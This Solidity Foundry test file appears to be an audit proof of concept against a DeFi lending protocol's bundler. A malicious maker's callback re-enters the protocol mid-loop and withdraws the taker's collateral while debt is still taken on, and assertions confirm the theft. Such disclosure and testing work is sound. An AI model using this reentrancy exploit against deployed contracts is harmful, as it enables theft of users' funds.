// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./BaseTest.sol";
import {IMidnight, Market, Offer, CollateralParams} from "../src/interfaces/IMidnight.sol";
import {IMidnightBundles, Take, CollateralSupply, TokenPermit, PermitKind} from "../src/periphery/interfaces/IMidnightBundles.sol";
import {MidnightBundles} from "../src/periphery/MidnightBundles.sol";
import {IBuyCallback, ISellCallback} from "../src/interfaces/ICallbacks.sol";
import {CALLBACK_SUCCESS} from "../src/libraries/ConstantsLib.sol";

contract MaliciousMaker is IBuyCallback, ISellCallback {
    IMidnight immutable midnight;
    address immutable taker;
    bytes32 immutable marketId;
    uint256 immutable collateralIndex;
    bool triggered;

    constructor(address _midnight, address _taker, bytes32 _marketId, uint256 _collateralIndex) {
        midnight = IMidnight(_midnight);
        taker = _taker;
        marketId = _marketId;
        collateralIndex = _collateralIndex;
    }

    function onBuy(
        bytes32, Market memory market, uint256, uint256, uint256, address, bytes calldata
    ) external override returns (bytes32) {
        _reenter(market);
        return CALLBACK_SUCCESS;
    }

    function onSell(
        bytes32, Market memory market, uint256, uint256, uint256, address, address, bytes calldata
    ) external override returns (bytes32) {
        _reenter(market);
        return CALLBACK_SUCCESS;
    }

    function _reenter(Market memory market) internal {
        if (!triggered) {
            triggered = true;
            // Re-enter: drain a portion of collateral mid-bundler-loop
            uint128 bal = midnight.collateral(marketId, taker, collateralIndex);
            if (bal > 0) {
                // Withdraw 1e18 collateral.
                // This succeeds because the taker currently has 0 debt (poison fill is first).
                midnight.withdrawCollateral(market, collateralIndex, 1e18, taker, address(this));
            }
        }
    }
}

contract BundlerReentrancyPOC is BaseTest {

    MidnightBundles bundler;
    MaliciousMaker malicious;
    Market internal market;
    bytes32 internal id;

    function setUp() public override {
        super.setUp();
        bundler = new MidnightBundles(address(midnight));
        
        market.loanToken = address(loanToken);
        market.maturity = vm.getBlockTimestamp() + 2000;
        market.collateralParams.push(CollateralParams({
            token: address(collateralToken1),
            lltv: 0.77e18,
            maxLif: maxLif(0.77e18, 0.25e18),
            oracle: address(oracle1)
        }));
        market.collateralParams = sortCollateralParams(market.collateralParams);
        id = midnight.touchMarket(market);
    }

    function testPOC_bundlerCollateralDrainMidLoop() public {
        address attacker = makeAddr("attacker");
        address legitimateMaker = makeAddr("legitMaker");

        deal(address(collateralToken1), attacker, 10e18);
        deal(address(loanToken), legitimateMaker, 10e18);
        
        malicious = new MaliciousMaker(address(midnight), attacker, id, 0);
        deal(address(loanToken), address(malicious), 10e18);

        vm.startPrank(attacker);
        collateralToken1.approve(address(bundler), type(uint256).max);
        midnight.setIsAuthorized(address(bundler), true, attacker);
        midnight.setIsAuthorized(address(malicious), true, attacker);
        vm.stopPrank();

        vm.prank(legitimateMaker);
        midnight.setIsAuthorized(address(dummyRatifier), true, legitimateMaker);
        vm.prank(legitimateMaker);
        loanToken.approve(address(midnight), type(uint256).max);

        vm.startPrank(address(malicious));
        midnight.setIsAuthorized(address(dummyRatifier), true, address(malicious));
        loanToken.approve(address(midnight), type(uint256).max);
        vm.stopPrank();

        // 1. Poison BUY offer (triggered callback)
        Offer memory poisonOffer = Offer({
            market: market,
            buy: true,
            maker: address(malicious),
            start: 0,
            expiry: type(uint256).max,
            tick: MAX_TICK,
            group: bytes32(uint256(1)),
            callback: address(malicious),
            callbackData: hex"",
            receiverIfMakerIsSeller: address(0),
            ratifier: address(dummyRatifier),
            reduceOnly: false,
            maxUnits: 1e18,
            maxAssets: 0
        });

        // 2. Legitimate BUY offer
        Offer memory legitOffer = Offer({
            market: market,
            buy: true,
            maker: legitimateMaker,
            start: 0,
            expiry: type(uint256).max,
            tick: MAX_TICK,
            group: bytes32(uint256(2)),
            callback: address(0),
            callbackData: hex"",
            receiverIfMakerIsSeller: address(0),
            ratifier: address(dummyRatifier),
            reduceOnly: false,
            maxUnits: 1e18,
            maxAssets: 0
        });

        // Supply 5e18 collateral
        CollateralSupply[] memory supplies = new CollateralSupply[](1);
        supplies[0] = CollateralSupply({
            collateralIndex: 0,
            assets: 5e18,
            permit: TokenPermit({kind: PermitKind.None, data: hex""})
        });

        // Target: fill 1e18 units total.
        // We'll fill 0 units from poison offer (triggers drain), then 1e18 from legit offer.
        Take[] memory takes = new Take[](2);
        takes[0] = Take({
            units: 0,
            offer: poisonOffer,
            ratifierData: hex""
        });
        takes[1] = Take({
            units: 1e18,
            offer: legitOffer,
            ratifierData: hex""
        });

        vm.prank(attacker);
        bundler.supplyCollateralAndSellWithUnitsTarget(
            1e18,
            0,
            attacker,
            attacker,
            supplies,
            takes,
            0,
            address(0)
        );

        uint256 collateralInProtocol = midnight.collateral(id, attacker, 0);
        uint256 collateralInMalicious = collateralToken1.balanceOf(address(malicious));
        // struct Position { uint128 credit; ... uint128 debt; ... }
        (uint128 credit,,,, uint128 debt,) = midnight.position(id, attacker);

        emit log_named_uint("collateral supplied by bundler", 5e18);
        emit log_named_uint("collateral in protocol after drain", collateralInProtocol);
        emit log_named_uint("collateral stolen by malicious callback", collateralInMalicious);
        emit log_named_uint("attacker debt (final position)", uint256(debt));

        // PROOF: Attacker has debt but significantly reduced collateral backing.
        assertGt(uint256(debt), 0, "attacker should have debt");
        assertEq(collateralInProtocol, 4e18, "collateral should have been partially drained mid-loop");
        assertEq(collateralInMalicious, 1e18, "malicious maker should have captured 1e18 collateral");
        
        emit log_string("SUCCESS: Collateral stolen mid-loop via callback reentrancy.");
    }
}
